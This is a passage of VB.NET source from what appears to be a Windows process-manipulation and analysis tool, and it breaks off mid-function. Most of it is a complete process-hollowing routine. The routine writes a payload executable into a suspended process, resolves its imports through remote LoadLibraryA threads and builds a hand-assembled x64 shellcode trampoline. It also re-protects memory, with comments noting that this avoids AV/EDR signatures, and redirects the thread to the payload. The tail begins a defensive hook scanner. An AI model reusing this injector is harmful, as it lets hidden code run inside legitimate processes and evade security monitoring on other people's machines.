                AppUtils.DebugLog("Hollow", $"  Section {sec.Name}: VA 0x{sec.VirtualAddress:X} ({sec.SizeOfRawData} bytes)", debugAction)
            Next

            ' ── Base relocations (if needed) ──────────────────────────────────
            ' Size==0 with VA!=0 would make ApplyBaseRelocations read past the end
            ' of the reloc block; require both fields non-zero.
            Dim delta As Long = remoteBase.ToInt64() - CLng(preferredBase)
            If delta <> 0 AndAlso pe.DataDirectories.Count > 5 AndAlso
               pe.DataDirectories(5).VirtualAddress <> 0 AndAlso
               pe.DataDirectories(5).Size <> 0 Then
                ApplyBaseRelocations(hProcess, remoteBase, pe, delta, debugAction)
            End If

            ' ── Resolve payload imports (IAT walker) ──────────────────────────
            ' Without this the payload starts with unresolved import thunks and
            ' crashes on its first Win32 API call.  Skipping the loader means we
            ' have to do the loader's job.  Runs BEFORE section re-protection
            ' since some payload IATs live in what will become read-only .rdata
            ' — WriteProcessMemory bypasses the protection, but doing it while
            ' pages are still RWX matches expectations and keeps the code
            ' straightforward to reason about.
            ResolvePayloadImports(hProcess, remoteBase, pe, targetIs32, CInt(pi.dwProcessId), debugAction)

            ' ── Re-protect per section characteristics ────────────────────────
            ' The whole image was mapped PAGE_EXECUTE_READWRITE for the writes +
            ' relocations above.  Leaving it that way is a strong AV/EDR signal
            ' (RWX MEM_PRIVATE containing code is the classic malware footprint).
            ' Downgrade each section to the protection its Characteristics imply.
            ' Headers get PAGE_READONLY — the loader normally maps them that way.
            Dim hdrOldProt As UInteger = 0
            VirtualProtectEx(hProcess, remoteBase, CUInt(headerSize), PAGE_READONLY, hdrOldProt)
            For Each sec In pe.Sections
                Dim regionSize As UInteger = If(sec.VirtualSize <> 0UI, sec.VirtualSize, sec.SizeOfRawData)
                If regionSize = 0UI Then Continue For
                Dim ch As UInteger = sec.Characteristics
                Dim isExec As Boolean = (ch And IMAGE_SCN_MEM_EXECUTE) <> 0UI
                Dim isRead As Boolean = (ch And IMAGE_SCN_MEM_READ) <> 0UI
                Dim isWrite As Boolean = (ch And IMAGE_SCN_MEM_WRITE) <> 0UI
                Dim prot As UInteger
                If isExec AndAlso isWrite Then
                    prot = PAGE_EXECUTE_READWRITE
                ElseIf isExec AndAlso isRead Then
                    prot = PAGE_EXECUTE_READ
                ElseIf isExec Then
                    prot = PAGE_EXECUTE
                ElseIf isWrite Then
                    prot = PAGE_READWRITE
                ElseIf isRead Then
                    prot = PAGE_READONLY
                Else
                    prot = PAGE_NOACCESS
                End If
                Dim secAddr As New IntPtr(remoteBase.ToInt64() + CLng(sec.VirtualAddress))
                Dim secOldProt As UInteger = 0
                If Not VirtualProtectEx(hProcess, secAddr, regionSize, prot, secOldProt) Then
                    AppUtils.DebugLog("Hollow", $"  Section {sec.Name}: VirtualProtectEx to 0x{prot:X} failed (err={Marshal.GetLastWin32Error()}) — leaving RWX", debugAction)
                Else
                    AppUtils.DebugLog("Hollow", $"  Section {sec.Name}: protected as 0x{prot:X}", debugAction)
                End If
            Next

            ' ── Update PEB ImageBaseAddress ───────────────────────────────────
            If targetIs32 Then
                Dim newBase32() As Byte = BitConverter.GetBytes(CUInt(remoteBase.ToInt64()))
                WriteProcessMemory(hProcess, New IntPtr(peb32Base.ToInt64() + PEB_IMAGEBASE_OFFSET_X86),
                                   newBase32, 4UI, writtenU)
            Else
                Dim newBase64() As Byte = BitConverter.GetBytes(remoteBase.ToInt64())
                WriteProcessMemory(hProcess, New IntPtr(pebBase.ToInt64() + PEB_IMAGEBASE_OFFSET_X64),
                                   newBase64, 8UI, writtenU)
            End If

            ' ── Redirect entry point ──────────────────────────────────────────
            Dim oep As Long = remoteBase.ToInt64() + CLng(pe.OptionalHeader.AddressOfEntryPoint)

            ' If the payload has TLS callbacks, they MUST run before the OEP —
            ' MSVC's /GS cookie initializer and __declspec(thread) block setup
            ' both live in callbacks.  Skipping them makes the payload crash on
            ' its first stack-guard check or TLS slot access.  Emit a small
            ' shellcode stub in the target that walks the callback array and
            ' JMPs to OEP; redirect the initial thread there instead.  Returns
            ' Zero for payloads without callbacks — in which case we redirect
            ' directly to OEP as before.
            Dim tlsTrampoline As IntPtr = TryEmitTlsCallbackTrampoline(hProcess, remoteBase, pe,
                                                                       targetIs32, oep, debugAction)
            Dim ripTarget As Long = If(tlsTrampoline <> IntPtr.Zero, tlsTrampoline.ToInt64(), oep)

            If targetIs32 Then
                ' WOW64 target: use Wow64GetThreadContext / Wow64SetThreadContext with the
                ' x86 WOW64_CONTEXT structure (size 0x2CC).  Set EIP, not RIP.
                Dim wow64Ctx As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE)
                Try
                    Marshal.Copy(New Byte(WOW64_CONTEXT_SIZE - 1) {}, 0, wow64Ctx, WOW64_CONTEXT_SIZE)
                    Marshal.WriteInt32(wow64Ctx, WOW64_CTX_FLAGS_OFF, CInt(WOW64_CONTEXT_CONTROL))
                    If Not Wow64GetThreadContext(hThread, wow64Ctx) Then
                        Throw New InvalidOperationException($"Wow64GetThreadContext failed (err {Marshal.GetLastWin32Error()})")
                    End If
                    Marshal.WriteInt32(wow64Ctx, WOW64_CTX_EIP_OFF, CInt(ripTarget And &HFFFFFFFFL))
                    If Not Wow64SetThreadContext(hThread, wow64Ctx) Then
                        Throw New InvalidOperationException($"Wow64SetThreadContext failed (err {Marshal.GetLastWin32Error()})")
                    End If
                Finally
                    Marshal.FreeHGlobal(wow64Ctx)
                End Try
            Else
                ' 64-bit target: use GetThreadContext / SetThreadContext with the
                ' 16-byte-aligned x64 CONTEXT structure (size 1232).  Set RIP.
                Dim rawBuf As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
                Dim aligned As New IntPtr((rawBuf.ToInt64() + 15L) And (Not 15L))
                Try
                    For i As Integer = 0 To CONTEXT64_SIZE - 1
                        Marshal.WriteByte(aligned, i, 0)
                    Next
                    Marshal.WriteInt32(aligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                    If Not GetThreadContext(hThread, aligned) Then
                        Throw New InvalidOperationException($"GetThreadContext failed (err {Marshal.GetLastWin32Error()})")
                    End If
                    Marshal.WriteInt64(aligned, CTX_RIP_OFF, ripTarget)
                    If Not SetThreadContext(hThread, aligned) Then
                        Throw New InvalidOperationException($"SetThreadContext failed (err {Marshal.GetLastWin32Error()})")
                    End If
                Finally
                    Marshal.FreeHGlobal(rawBuf)
                End Try
            End If
            If tlsTrampoline <> IntPtr.Zero Then
                AppUtils.DebugLog("Hollow", $"Thread RIP → TLS trampoline 0x{ripTarget:X} → OEP 0x{oep:X}", debugAction)
            Else
                AppUtils.DebugLog("Hollow", $"Thread RIP → OEP 0x{ripTarget:X}", debugAction)
            End If

            ResumeThread(hThread)
            AppUtils.DebugLog("Hollow", $"complete. Hollow PID: {pi.dwProcessId}", debugAction)

            hollowDone = True
            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"Process hollowed. PID: {pi.dwProcessId}, payload EP: 0x{oep:X}" &
                           If(tlsTrampoline <> IntPtr.Zero, $" (via TLS trampoline 0x{ripTarget:X})", ""),
                .SpawnedProcessId = pi.dwProcessId
            }
        Catch ex As Exception
            Return InjectionResult.Fail($"Process hollowing failed: {ex.Message}")
        Finally
            If Not hollowDone AndAlso pi.hProcess <> IntPtr.Zero Then
                TerminateProcess(pi.hProcess, 1UI)
            End If
            If pi.hProcess <> IntPtr.Zero Then CloseHandle(pi.hProcess)
            If pi.hThread <> IntPtr.Zero Then CloseHandle(pi.hThread)
        End Try
    End Function

    ' Applies base relocations to the payload already written to the remote process.
    ' Relocation directory is data directory index 5.
    Private Sub ApplyBaseRelocations(hProcess As IntPtr, remoteBase As IntPtr,
                                      pe As PeInspector.PeFileInfo, delta As Long,
                                      debugAction As Action(Of String))
        Dim relocDir = pe.DataDirectories(5)
        Dim offset As Integer = pe.RvaToOffset(relocDir.VirtualAddress)
        Dim endOff As Integer = offset + CInt(relocDir.Size)
        Dim data = pe.FileBytes
        Dim patchCount As Integer = 0

        Do While offset + 8 <= endOff
            Dim blockVA As UInteger = BitConverter.ToUInt32(data, offset)
            Dim blockSize As UInteger = BitConverter.ToUInt32(data, offset + 4)
            If blockSize < 8UI OrElse blockVA = 0UI Then Exit Do

            Dim entryCount As Integer = CInt((blockSize - 8UI) \ 2UI)
            For i As Integer = 0 To entryCount - 1
                Dim entry As UShort = BitConverter.ToUInt16(data, offset + 8 + i * 2)
                Dim relocType As Integer = entry >> 12
                Dim relocOffset As Integer = entry And &HFFF

                If relocType = 10 Then  ' IMAGE_REL_BASED_DIR64 (x64, 8-byte)
                    Dim targetRva As Long = CLng(blockVA) + relocOffset
                    Dim remoteAddr As New IntPtr(remoteBase.ToInt64() + targetRva)
                    Dim patchBytes(7) As Byte
                    Dim read As Integer = 0
                    Rpm(hProcess, remoteAddr, patchBytes, 8, read)
                    Dim original As Long = BitConverter.ToInt64(patchBytes, 0)
                    BitConverter.GetBytes(original + delta).CopyTo(patchBytes, 0)
                    Dim written As UInteger = 0
                    WriteProcessMemory(hProcess, remoteAddr, patchBytes, 8UI, written)
                    patchCount += 1
                ElseIf relocType = 3 Then  ' IMAGE_REL_BASED_HIGHLOW (x86, 4-byte)
                    Dim targetRva As Long = CLng(blockVA) + relocOffset
                    Dim remoteAddr As New IntPtr(remoteBase.ToInt64() + targetRva)
                    Dim patchBytes(3) As Byte
                    Dim read As Integer = 0
                    Rpm(hProcess, remoteAddr, patchBytes, 4, read)
                    Dim original As Long = CLng(BitConverter.ToUInt32(patchBytes, 0))
                    BitConverter.GetBytes(CUInt(original + delta)).CopyTo(patchBytes, 0)
                    Dim written As UInteger = 0
                    WriteProcessMemory(hProcess, remoteAddr, patchBytes, 4UI, written)
                    patchCount += 1
                End If
            Next
            offset += CInt(blockSize)
        Loop
        AppUtils.DebugLog("Hollow", $"Applied {patchCount} base relocation(s)", debugAction)
    End Sub

    ' Walks the payload's import directory (data dir 1) and patches each IAT
    ' slot with the resolved function VA in the target.  Without this, the
    ' payload starts with unresolved import thunks and crashes on its first
    ' Win32 API call — which is the single biggest reason "classic" hollowing
    ' fails on normal EXE payloads (CRT-linked apps have hundreds of imports).
    '
    ' For each imported DLL:
    '   1. Ensure it's loaded in the target (force-load via CreateRemoteThread
    '      + LoadLibraryA if the loader hasn't gotten to it yet).
    '   2. Read its disk copy's export table for name→RVA.
    '   3. For each thunk in the payload's ILT: look up the name/ordinal in
    '      that map, compute funcVa = dllBase + funcRva, write to the IAT.
    '
    ' Forwarded exports are silently skipped (GetDllExportedFunctions filters
    ' them out).  A payload that imports a forwarded function still gets a
    ' null IAT slot and will crash if it calls that function.  Full forwarder
    ' chain resolution is a future improvement.
    Private Sub ResolvePayloadImports(hProcess As IntPtr,
                                      remoteBase As IntPtr,
                                      pe As PeInspector.PeFileInfo,
                                      targetIs32 As Boolean,
                                      targetPid As Integer,
                                      debugAction As Action(Of String))
        If pe.DataDirectories.Count < 2 Then Return
        Dim importDir = pe.DataDirectories(1)
        If importDir.VirtualAddress = 0UI OrElse importDir.Size = 0UI Then
            AppUtils.DebugLog("IAT", "Payload has no import directory — skipping IAT resolution.", debugAction)
            Return
        End If

        Dim importOff As Integer = pe.RvaToOffset(importDir.VirtualAddress)
        If importOff < 0 Then
            AppUtils.DebugLog("IAT", "Import directory RVA could not be mapped to file offset.", debugAction)
            Return
        End If

        Dim data = pe.FileBytes
        Dim ptrSize As Integer = If(targetIs32, 4, 8)
        Dim ordinalFlag As ULong = If(targetIs32, &H80000000UL, &H8000000000000000UL)
        Const descSize As Integer = 20      ' sizeof(IMAGE_IMPORT_DESCRIPTOR)

        Dim descOff As Integer = importOff
        Dim totalResolved As Integer = 0
        Dim totalUnresolved As Integer = 0
        Dim dllCount As Integer = 0

        Do
            If descOff + descSize > data.Length Then Exit Do
            Dim origFirstThunk As UInteger = BitConverter.ToUInt32(data, descOff)
            Dim nameRva As UInteger = BitConverter.ToUInt32(data, descOff + 12)
            Dim firstThunk As UInteger = BitConverter.ToUInt32(data, descOff + 16)
            ' Null descriptor terminates the array.
            If nameRva = 0 AndAlso firstThunk = 0 Then Exit Do

            Dim nameOff As Integer = pe.RvaToOffset(nameRva)
            Dim dllName As String = If(nameOff >= 0, ReadNullTermAscii(data, nameOff, 260), "")
            If String.IsNullOrEmpty(dllName) Then
                descOff += descSize
                Continue Do
            End If
            dllCount += 1
            AppUtils.DebugLog("IAT", $"  {dllName}", debugAction)

            Dim dllBase As IntPtr = EnsureDllLoadedInTarget(hProcess, targetPid, dllName, debugAction)
            If dllBase = IntPtr.Zero Then
                AppUtils.DebugLog("IAT", $"    could not resolve '{dllName}' in target — its imports will be null", debugAction)
                descOff += descSize
                Continue Do
            End If

            Dim dllDiskPath As String = GetRemoteModulePath(targetPid, dllName, debugAction)
            Dim exportMap = BuildDllExportMap(dllDiskPath, debugAction)

            ' If the ILT is missing (bound imports), fall back to reading the
            ' IAT's own name-table pointers — layout is identical for lookup.
            Dim iltRva As UInteger = If(origFirstThunk <> 0UI, origFirstThunk, firstThunk)
            Dim iltOff As Integer = pe.RvaToOffset(iltRva)
            If iltOff < 0 Then
                descOff += descSize
                Continue Do
            End If

            Dim thunkIdx As Integer = 0
            Do
                Dim readAt As Integer = iltOff + thunkIdx * ptrSize
                If readAt + ptrSize > data.Length Then Exit Do
                Dim thunk As ULong = If(targetIs32,
                                        CULng(BitConverter.ToUInt32(data, readAt)),
                                        BitConverter.ToUInt64(data, readAt))
                If thunk = 0UL Then Exit Do

                Dim funcRva As UInteger = 0
                Dim lookupName As String = ""
                If (thunk And ordinalFlag) <> 0UL Then
                    ' Ordinal import — "#<ord>" is the key BuildExportMap uses for ordinal-only exports.
                    Dim ord As Integer = CInt(thunk And &HFFFFUL)
                    lookupName = $"#{ord}"
                    If exportMap.ContainsKey(lookupName) Then funcRva = exportMap(lookupName)
                Else
                    ' Name import — thunk (low 32 bits) is an RVA to IMAGE_IMPORT_BY_NAME (hint word + null-term ASCII name).
                    Dim byNameOff As Integer = pe.RvaToOffset(CUInt(thunk And &HFFFFFFFFUL))
                    If byNameOff >= 0 AndAlso byNameOff + 2 < data.Length Then
                        lookupName = ReadNullTermAscii(data, byNameOff + 2, 260)
                        If exportMap.ContainsKey(lookupName) Then funcRva = exportMap(lookupName)
                    End If
                End If

                Dim iatSlot As New IntPtr(remoteBase.ToInt64() + CLng(firstThunk) + thunkIdx * ptrSize)
                If funcRva <> 0UI Then
                    Dim funcVa As Long = dllBase.ToInt64() + CLng(funcRva)
                    Dim slotBytes() As Byte = If(targetIs32,
                                                 BitConverter.GetBytes(CUInt(funcVa And &HFFFFFFFFL)),
                                                 BitConverter.GetBytes(funcVa))
                    Dim written As UInteger = 0
                    WriteProcessMemory(hProcess, iatSlot, slotBytes, CUInt(ptrSize), written)
                    totalResolved += 1
                Else
                    AppUtils.DebugLog("IAT", $"    unresolved: {dllName}!{lookupName}", debugAction)
                    totalUnresolved += 1
                End If

                thunkIdx += 1
            Loop

            descOff += descSize
        Loop

        AppUtils.DebugLog("IAT", $"resolution: {totalResolved} slot(s) patched, {totalUnresolved} unresolved across {dllCount} DLL(s).", debugAction)
    End Sub

    ' Ensures a named DLL is loaded in the target process, force-loading via
    ' CreateRemoteThread(LoadLibraryA) if it isn't already.  Returns the DLL's
    ' remote base address, or IntPtr.Zero on failure.
    '
    ' Relies on kernel32.dll being loaded in the target at CREATE_SUSPENDED —
    ' modern Windows (7+) maps both ntdll and kernel32 before returning from
    ' NtCreateUserProcess, so LoadLibraryA is resolvable at this stage even
    ' though LdrpInitializeProcess hasn't run yet.
    Private Function EnsureDllLoadedInTarget(hProcess As IntPtr, pid As Integer, dllName As String,
                                             debugAction As Action(Of String)) As IntPtr
        Dim baseAddr As IntPtr = GetRemoteModuleBase(pid, dllName, debugAction)
        If baseAddr <> IntPtr.Zero Then Return baseAddr

        Dim loadLibA As IntPtr = GetRemoteFunctionAddress(pid, "kernel32.dll", "LoadLibraryA", debugAction)
        If loadLibA = IntPtr.Zero Then
            AppUtils.DebugLog("IAT", $"  LoadLibraryA not resolvable in target — cannot force-load '{dllName}'.", debugAction)
            Return IntPtr.Zero
        End If

        Dim nameBytes As Byte() = System.Text.Encoding.ASCII.GetBytes(dllName & vbNullChar)
        Dim remoteName As IntPtr = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(nameBytes.Length),
                                                   MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
        If remoteName = IntPtr.Zero Then Return IntPtr.Zero
        Try
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteName, nameBytes, CUInt(nameBytes.Length), written) Then
                Return IntPtr.Zero
            End If

            Dim tid As UInteger = 0
            Dim hThread As IntPtr = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI, loadLibA, remoteName, 0UI, tid)
            If hThread = IntPtr.Zero Then Return IntPtr.Zero
            Try
                WaitForSingleObject(hThread, 10000UI)
                baseAddr = GetRemoteModuleBase(pid, dllName, debugAction)
                Return baseAddr
            Finally
                CloseHandle(hThread)
            End Try
        Finally
            VirtualFreeEx(hProcess, remoteName, 0UI, MEM_RELEASE)
        End Try
    End Function

    ' Reads a null-terminated ASCII string from a file byte buffer, capped at
    ' maxLen to guard against a missing null terminator running to end-of-file.
    Private Function ReadNullTermAscii(data() As Byte, offset As Integer, maxLen As Integer) As String
        If data Is Nothing OrElse offset < 0 OrElse offset >= data.Length Then Return ""
        Dim endPos As Integer = offset
        Dim limit As Integer = Math.Min(offset + maxLen, data.Length)
        While endPos < limit AndAlso data(endPos) <> 0
            endPos += 1
        End While
        Return System.Text.Encoding.ASCII.GetString(data, offset, endPos - offset)
    End Function

    ' Builds a case-insensitive name→RVA map from a DLL's on-disk exports.
    ' Reuses GetDllExportedFunctions which already handles the parsing.
    Private Function BuildDllExportMap(dllPath As String,
                                       debugAction As Action(Of String)) As Dictionary(Of String, UInteger)
        Dim map As New Dictionary(Of String, UInteger)(StringComparer.OrdinalIgnoreCase)
        If String.IsNullOrEmpty(dllPath) OrElse Not IO.File.Exists(dllPath) Then Return map
        Dim exports = GetDllExportedFunctions(dllPath, debugAction)
        For Each e In exports
            Dim colonIdx As Integer = e.LastIndexOf(":"c)
            If colonIdx < 0 Then Continue For
            Dim n As String = e.Substring(0, colonIdx)
            Try
                Dim rvaStr As String = e.Substring(colonIdx + 1)
                If rvaStr.StartsWith("0x", StringComparison.OrdinalIgnoreCase) Then rvaStr = rvaStr.Substring(2)
                map(n) = Convert.ToUInt32(rvaStr, 16)
            Catch
            End Try
        Next
        Return map
    End Function

    ' Writes a small x64 shellcode stub in the target that:
    '   1. Walks the payload's TLS callback array (VA from IMAGE_TLS_DIRECTORY.AddressOfCallBacks).
    '   2. Calls each callback with (imageBase, DLL_PROCESS_ATTACH, NULL).
    '   3. Jumps to the payload's real OEP.
    ' Returns the stub's remote VA, or IntPtr.Zero if the payload has no TLS
    ' callbacks — in which case the caller should redirect RIP directly to OEP.
    '
    ' Payloads compiled with MSVC's /GS or __declspec(thread) globals almost
    ' always have TLS callbacks that set up the security cookie / TLS block.
    ' Skipping them crashes the payload before its own entry point runs, and
    ' that's the second-biggest reason classic hollowing has bad EXE coverage.
    Private Function TryEmitTlsCallbackTrampoline(hProcess As IntPtr,
                                                  remoteBase As IntPtr,
                                                  pe As PeInspector.PeFileInfo,
                                                  targetIs32 As Boolean,
                                                  entryVa As Long,
                                                  debugAction As Action(Of String)) As IntPtr
        If pe.DataDirectories.Count < 10 Then Return IntPtr.Zero
        Dim tlsDir = pe.DataDirectories(9)
        If tlsDir.VirtualAddress = 0UI OrElse tlsDir.Size = 0UI Then Return IntPtr.Zero

        Dim tlsOff As Integer = pe.RvaToOffset(tlsDir.VirtualAddress)
        If tlsOff < 0 Then Return IntPtr.Zero

        If targetIs32 Then
            AppUtils.DebugLog("TLS", "callback trampoline is x64-only for now — 32-bit payload's TLS callbacks will be skipped.", debugAction)
            Return IntPtr.Zero
        End If

        ' IMAGE_TLS_DIRECTORY64.AddressOfCallBacks is at +0x18, a VA.  Relocations
        ' already ran, so this VA already reflects the actual mapped base.
        Dim data = pe.FileBytes
        If tlsOff + &H20 > data.Length Then Return IntPtr.Zero
        Dim addrOfCallbacksVa As ULong = BitConverter.ToUInt64(data, tlsOff + &H18)
        If addrOfCallbacksVa = 0UL Then Return IntPtr.Zero

        ' Sanity-check that at least one non-null callback exists — otherwise
        ' emitting the trampoline is pointless (and the extra RWX allocation
        ' would be a needless malware signature).
        Dim firstCb(7) As Byte
        Dim readCount As Integer = 0
        If Not Rpm(hProcess, New IntPtr(CLng(addrOfCallbacksVa)), firstCb, 8, readCount) OrElse readCount < 8 Then
            Return IntPtr.Zero
        End If
        If BitConverter.ToUInt64(firstCb, 0) = 0UL Then
            AppUtils.DebugLog("TLS", "callback array is empty — skipping trampoline.", debugAction)
            Return IntPtr.Zero
        End If

        ' Emit shellcode.  Kernel gives us a 16-aligned RSP on thread entry.
        ' We sub rsp, 0x28 (shadow + 8 to hit fastcall's mod-16-=-8-before-call)
        ' before entering the loop; each iteration reuses that frame.
        Dim sc As New List(Of Byte)()

        ' sub rsp, 0x28
        sc.AddRange({&H48, &H83, &HEC, &H28})
        ' mov rbx, addrOfCallbacksVa      ; rbx = pointer into the callback array
        sc.AddRange({&H48, &HBB})
        sc.AddRange(BitConverter.GetBytes(addrOfCallbacksVa))
        Dim loopStart As Integer = sc.Count
        ' mov rax, [rbx]
        sc.AddRange({&H48, &H8B, &H3})
        ' test rax, rax
        sc.AddRange({&H48, &H85, &HC0})
        ' jz done  (rel8 — patched later)
        sc.AddRange({&H74, &H0})
        Dim jzPatchIdx As Integer = sc.Count - 1
        ' mov rcx, imageBase              ; arg 0 = HMODULE
        sc.AddRange({&H48, &HB9})
        sc.AddRange(BitConverter.GetBytes(remoteBase.ToInt64()))
        ' mov edx, 1                      ; arg 1 = DLL_PROCESS_ATTACH
        sc.AddRange({&HBA, &H1, &H0, &H0, &H0})
        ' xor r8, r8                      ; arg 2 = NULL
        sc.AddRange({&H4D, &H31, &HC0})
        ' call rax
        sc.AddRange({&HFF, &HD0})
        ' add rbx, 8                      ; next callback slot
        sc.AddRange({&H48, &H83, &HC3, &H8})
        ' jmp loop  (rel8 backward)
        Dim jmpFromNext As Integer = sc.Count + 2
        Dim jmpDisp As Integer = loopStart - jmpFromNext
        sc.AddRange({&HEB, CByte(jmpDisp And &HFF)})

        ' done:
        Dim doneOffset As Integer = sc.Count
        ' add rsp, 0x28
        sc.AddRange({&H48, &H83, &HC4, &H28})
        ' mov rax, entryVa
        sc.AddRange({&H48, &HB8})
        sc.AddRange(BitConverter.GetBytes(entryVa))
        ' jmp rax                          ; hand off to the payload's real OEP
        sc.AddRange({&HFF, &HE0})

        ' Patch the jz displacement (post-jz byte position → done)
        Dim jzFromNext As Integer = jzPatchIdx + 1
        sc(jzPatchIdx) = CByte((doneOffset - jzFromNext) And &HFF)

        Dim stubAddr As IntPtr = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(sc.Count),
                                                MEM_COMMIT Or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        If stubAddr = IntPtr.Zero Then
            AppUtils.DebugLog("TLS", $"trampoline VirtualAllocEx failed: err {Marshal.GetLastWin32Error()}", debugAction)
            Return IntPtr.Zero
        End If
        Dim wrote As UInteger = 0
        If Not WriteProcessMemory(hProcess, stubAddr, sc.ToArray(), CUInt(sc.Count), wrote) Then
            AppUtils.DebugLog("TLS", $"trampoline WriteProcessMemory failed: err {Marshal.GetLastWin32Error()}", debugAction)
            Return IntPtr.Zero
        End If
        AppUtils.DebugLog("TLS", $"callback trampoline @ 0x{stubAddr.ToInt64():X} ({sc.Count} bytes) — will invoke callbacks then JMP 0x{entryVa:X}", debugAction)
        Return stubAddr
    End Function

    ' =========================================================================
    ' Inline hook / IAT hook scanner (#2 / #3)
    ' =========================================================================
    ' For every loaded module in the target process: parses the on-disk export
    ' table via PeInspector, reads each module's executable sections from live
    ' process memory in ONE ReadProcessMemory per section (huge speed win over
    ' one-RPM-per-export), and flags exports whose first 16 bytes differ from
    ' the on-disk copy AND look like a known hook prologue.
    '
    ' Comparing against disk removes the biggest source of false positives:
    ' - MSVC incremental-link ILT thunks that legitimately start with JMP rel32
    ' - Delay-load stubs that legitimately start with FF 25 …
    ' - Data exports that just happen to have bytes matching a prologue
    '
    ' Exports whose RVA falls outside any executable section (data exports,
    ' resource pointers, etc.) are skipped rather than reported as hooks.
    ' Detection is bitness-aware: x64-only patterns are only checked for x64
    ' modules; the x86 equivalents are only checked for x86 modules.
    Public Function ScanForHooks(processId As Integer,
                                  Optional debugAction As Action(Of String) = Nothing,
                                  Optional includeClean As Boolean = True,
                                  Optional ct As Threading.CancellationToken = Nothing) As List(Of HookResult)
        Dim results As New List(Of HookResult)()

        Const TH32CS_SNAPMODULE_FLAGS As UInteger = &H8UI Or &H10UI
        Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE_FLAGS, CUInt(processId))
        If snap = INVALID_HANDLE_VALUE Then
            AppUtils.DebugLog("HookScan", $"CreateToolhelp32Snapshot failed (err {Marshal.GetLastWin32Error()})", debugAction)
            Return results
        End If

        Dim access As UInteger = PROCESS_VM_READ Or PROCESS_QUERY_LIMITED_INFORMATION
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Dim gle As Integer = Marshal.GetLastWin32Error()
            CloseHandle(snap)
            AppUtils.DebugLog("HookScan", $"OpenProcess failed (err {gle})", debugAction)
            Return results
        End If

        Const IMAGE_SCN_MEM_EXECUTE As UInteger = &H20000000UI
        Const CHECK_BYTES As Integer = 16
        Const MAX_SECTION_READ As UInteger = 16UI * 1024UI * 1024UI    ' cap at 16 MB per section

        Dim totalExports As Integer = 0
        Dim forwarderSkipped As Integer = 0
        Dim dataExportSkipped As Integer = 0

        ' Resolved once so the completion log identifies the target even when
        ' the caller didn't stash the PID → name mapping.  Tolerate failure —
        ' the process may exit between snapshot and completion.
        Dim procName As String = "?"
        Try
            procName = Process.GetProcessById(processId).ProcessName
        Catch
        End Try

        ' Build the module range table once — hook-target resolution ("this
        ' MOVABS-JMP lands inside Docker Desktop.exe") needs it for every
        ' hooked export, and Toolhelp is the same primitive we're already
        ' iterating below.
        Dim moduleRanges As New List(Of (Base As Long, [End] As Long, Name As String))()
        Try
            Dim rangeEntry As New MODULEENTRY32()
            rangeEntry.dwSize = CUInt(Marshal.SizeOf(rangeEntry))
            If Module32First(snap, rangeEntry) Then
                Do
                    Dim b As Long = rangeEntry.modBaseAddr.ToInt64()
                    moduleRanges.Add((b, b + CLng(rangeEntry.modBaseSize),
                                      IO.Path.GetFileName(rangeEntry.szModule)))
                Loop While Module32Next(snap, rangeEntry)
            End If
        Catch
        End Try
        moduleRanges.Sort(Function(a, b) a.Base.CompareTo(b.Base))

        Dim moduleErrors As Integer = 0
        Try
            Dim modEntry As New MODULEENTRY32()
            modEntry.dwSize = CUInt(Marshal.SizeOf(modEntry))

            If Module32First(snap, modEntry) Then
                Do
                    If ct.IsCancellationRequested Then Exit Do

                    Dim remoteBase As Long = modEntry.modBaseAddr.ToInt64()
                    Dim modName As String = IO.Path.GetFileName(modEntry.szModule)
                    Dim diskPath As String = modEntry.szExePath

                    ' Each module gets its own Try — a single ParsePe/RPM/
                    ' reloc-apply blow-up used to kill the whole scan and
                    ' leave later modules unscanned. Now we log and move on.
                    Try

                    If Not IO.File.Exists(diskPath) Then Continue Do

                    Dim pe = PeInspector.ParsePe(diskPath)
                    If Not pe.IsValidPe OrElse pe.ExportDirectory Is Nothing Then Continue Do
                    If pe.ExportDirectory.Functions.Count = 0 Then Continue Do

                    Dim is64 As Boolean = pe.IsPe32Plus

                    ' Rebase delta: bytes patched by the loader when the module
                    ' didn't land at its preferred ImageBase (i.e. always, with
                    ' ASLR).  Any absolute pointer in the first few instructions
                    ' of a function (very common in x86 API-set forwarder stubs
                    ' — FF 25 abs32, 68 abs32, A1 abs32, etc.) will read
                    ' differently from disk unless we replay the same fixups the
                    ' loader applied.  Without this, an x86 scan flags virtually
                    ' every function in every rebased system DLL.
                    '
                    ' PE32+ ImageBase is a 64-bit UNSIGNED field and in exotic
                    ' images can have the top bit set — a direct CLng() throws
                    ' OverflowException under VB's default overflow checks and
                    ' used to take the whole scan down. Reinterpret the bits
                    ' through BitConverter so an ImageBase > Int64.MaxValue is
                    ' just a large negative signed value, which still gives
                    ' arithmetically correct wrap-around when we compute delta.
                    Dim imageBaseSigned As Long =
                        BitConverter.ToInt64(BitConverter.GetBytes(pe.OptionalHeader.ImageBase), 0)
                    Dim baseDelta As Long = remoteBase - imageBaseSigned
                    Dim relocRvas() As UInteger = Nothing
                    Dim relocKinds() As Byte = Nothing
                    If baseDelta <> 0L AndAlso pe.BaseRelocations IsNot Nothing Then
                        BuildRelocIndex(pe, relocRvas, relocKinds)
                    End If

                    ' One RPM per executable section, reused for every export in it (#5).
                    Dim execSections = pe.Sections.
                        Where(Function(s) (s.Characteristics And IMAGE_SCN_MEM_EXECUTE) <> 0UI).
                        ToList()
                    If execSections.Count = 0 Then Continue Do

                    Dim liveBySection As New Dictionary(Of PeInspector.SectionHeader, Byte())
                    For Each sec In execSections
                        Dim vSize As UInteger = If(sec.VirtualSize <> 0UI, sec.VirtualSize, sec.SizeOfRawData)
                        If vSize = 0UI Then Continue For
                        Dim readSize As Integer = CInt(Math.Min(vSize, MAX_SECTION_READ))
                        Dim buf(readSize - 1) As Byte
                        Dim rd As Integer = 0
                        Dim secBase As New IntPtr(remoteBase + CLng(sec.VirtualAddress))
                        If Rpm(hProcess, secBase, buf, readSize, rd) AndAlso rd > 0 Then
